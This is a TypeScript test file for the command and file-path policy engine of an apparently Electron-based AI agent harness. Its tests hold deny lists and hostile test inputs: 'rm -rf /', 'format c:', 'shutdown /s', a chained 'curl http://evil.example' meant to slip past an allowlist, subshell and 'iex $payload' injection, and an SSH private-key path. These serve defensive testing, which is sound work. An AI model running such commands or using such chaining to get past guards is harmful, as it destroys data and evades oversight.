import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  evaluateFilePathPolicy,
  evaluateToolPolicy,
  isCommandFullyAllowlisted,
  matchDenyPattern,
  splitShellCommandSegments
} from '../electron/core/policy';
import type { HarnessConfig } from '../shared/types';

function makeTestConfig(): HarnessConfig {
  return {
    theme: 'light',
    layoutDensity: 'engineering',
    sendShortcut: 'enter',
    queueBehavior: 'queue',
    approvalMode: 'ask',
    workspaceDir: path.join(os.tmpdir(), 'hh-test-ws'),
    defaultProjectsDir: path.join(os.tmpdir(), 'hh-test-projects'),
    defaultScratchDir: path.join(os.tmpdir(), 'hh-test-scratch'),
    onboardingCompleted: true,
    activePromptProfileId: 'engineering',
    promptProfiles: [],
    endpoints: [],
    defaultEndpointId: null,
    defaultModel: '',
    defaultReasoningEffort: 'medium',
    orchestrator: {
      enabled: false,
      plannerEndpointId: null,
      plannerModel: '',
      workerEndpointId: null,
      workerModel: '',
      workerApprovalMode: 'read-only',
      plannerInstruction: ''
    },
    ensemble: { busEnabled: true, maxAutoRelayHops: 3, injectSharedBoard: true },
    mcpServers: [],
    preventSleep: false,
    minimizeToTray: false,
    stepDetailLevel: 'concise',
    language: 'zh-CN',
    fontFamily: 'misans',
    customFontFamily: '',
    fontSize: 14,
    fontWeight: 400,
    highContrast: false,
    accentColor: '',
    notifications: { enabled: false, soundEnabled: false, volume: 80 },
    shortcuts: {
      search: 'Ctrl+K',
      newChat: 'Ctrl+N',
      settings: 'Ctrl+,',
      toggleSidebar: 'Ctrl+B',
      toggleTerminal: 'Ctrl+J',
      navBack: 'Alt+ArrowLeft',
      navForward: 'Alt+ArrowRight',
      prevConv: 'Alt+ArrowUp',
      nextConv: 'Alt+ArrowDown'
    },
    permissions: {
      allowCommandPrefixes: ['git status', 'git diff', 'npm run typecheck'],
      denyCommandPatterns: ['rm -rf /', 'format', 'format c:', 'Remove-Item -Recurse -Force', 'shutdown /s']
    },
    hooks: { enabled: false, afterFileEditCommand: '', afterTurnCommand: '' },
    browser: { linkOpenMode: 'builtin', downloadDir: '', allowUrlPatterns: [], denyUrlPatterns: [] }
  };
}

describe('PolicyEngine — Chained Shell Command Security', () => {
  it('splits chained commands while respecting quotes', () => {
    const res = splitShellCommandSegments(`git status && echo "a;b|c" ; npm run typecheck`);
    expect(res.hasSubshellOrEval).toBe(false);
    expect(res.segments).toEqual(['git status', 'echo "a;b|c"', 'npm run typecheck']);
  });

  it('detects subshells and Invoke-Expression', () => {
    expect(splitShellCommandSegments('git status $(whoami)').hasSubshellOrEval).toBe(true);
    expect(splitShellCommandSegments('git status; iex $payload').hasSubshellOrEval).toBe(true);
  });

  it('prevents Format-List false positives while catching real disk format and chained rm', () => {
    const deny = ['format', 'format c:', 'rm -rf /', 'shutdown /s'];
    expect(matchDenyPattern('Get-ChildItem | Format-List Name', deny)).toBeNull();
    expect(matchDenyPattern('prettier --format src/index.ts', deny)).toBeNull();
    expect(matchDenyPattern('format c: /q', deny)).not.toBeNull();
    expect(matchDenyPattern('git status; rm -rf /', deny)).toBe('rm -rf /');
  });

  it('blocks allowlist prefix bypass via command chaining or subshells', () => {
    const allow = ['git status', 'git diff'];
    const deny = ['rm -rf /'];
    expect(isCommandFullyAllowlisted('git status', allow, deny)).toBe(true);
    expect(isCommandFullyAllowlisted('git status && git diff --stat', allow, deny)).toBe(true);
    expect(isCommandFullyAllowlisted('git status; curl http://evil.example', allow, deny)).toBe(false);
    expect(isCommandFullyAllowlisted('git status $(rm -rf /)', allow, deny)).toBe(false);
  });
});

describe('PolicyEngine — FS Sandbox & Approval Tiers', () => {
  it('flags sensitive credential paths and out-of-workspace writes', () => {
    const ws = path.join(os.tmpdir(), 'hh-test-ws');
    const sshKey = path.join(os.homedir(), '.ssh', 'id_rsa');
    const sshEval = evaluateFilePathPolicy({ targetPath: sshKey, workspaceDir: ws });
    expect(sshEval.isSensitivePath).toBe(true);

    const outsideFile = path.join(os.tmpdir(), 'some-other-folder', 'a.txt');
    const outEval = evaluateFilePathPolicy({ targetPath: outsideFile, workspaceDir: ws });
    expect(outEval.insideWorkspace).toBe(false);
  });

  it('enforces Plan Mode, Read-Only, Auto (out-of-workspace guard), and Unrestricted', () => {
    const cfg = makeTestConfig();
    const ws = cfg.workspaceDir;

    // Plan mode blocks writes
    const planDecision = evaluateToolPolicy({
      toolName: 'write_file',
      args: { path: 'a.ts' },
      risk: 'write',
      isCollabTool: false,
      executionMode: 'plan',
      approvalMode: 'auto',
      config: cfg,
      workspaceDir: ws,
      resolvedFilePath: path.join(ws, 'a.ts'),
      sessionAutoApproved: new Set()
    });
    expect(planDecision.action).toBe('deny');

    // Auto mode auto-allows inside workspace, but asks for outside-workspace write
    const insideAuto = evaluateToolPolicy({
      toolName: 'write_file',
      args: { path: 'a.ts' },
      risk: 'write',
      isCollabTool: false,
      executionMode: 'execute',
      approvalMode: 'auto',
      config: cfg,
      workspaceDir: ws,
      resolvedFilePath: path.join(ws, 'a.ts'),
      sessionAutoApproved: new Set()
    });
    expect(insideAuto.action).toBe('allow');

    const outsideAuto = evaluateToolPolicy({
      toolName: 'write_file',
      args: { path: '../outside.ts' },
      risk: 'write',
      isCollabTool: false,
      executionMode: 'execute',
      approvalMode: 'auto',
      config: cfg,
      workspaceDir: ws,
      resolvedFilePath: path.join(os.tmpdir(), 'unrelated-dir', 'outside.ts'),
      sessionAutoApproved: new Set()
    });
    expect(outsideAuto.action).toBe('ask');
    expect(outsideAuto.canRememberSession).toBe(false);
    expect(outsideAuto.warningTag).toContain('工作区外写入');

    // Unrestricted bypasses prompts
    const unrestricted = evaluateToolPolicy({
      toolName: 'run_command',
      args: { command: 'rm -rf /' },
      risk: 'exec',
      isCollabTool: false,
      executionMode: 'execute',
      approvalMode: 'unrestricted',
      config: cfg,
      workspaceDir: ws,
      sessionAutoApproved: new Set()
    });
    expect(unrestricted.action).toBe('allow');
  });
});
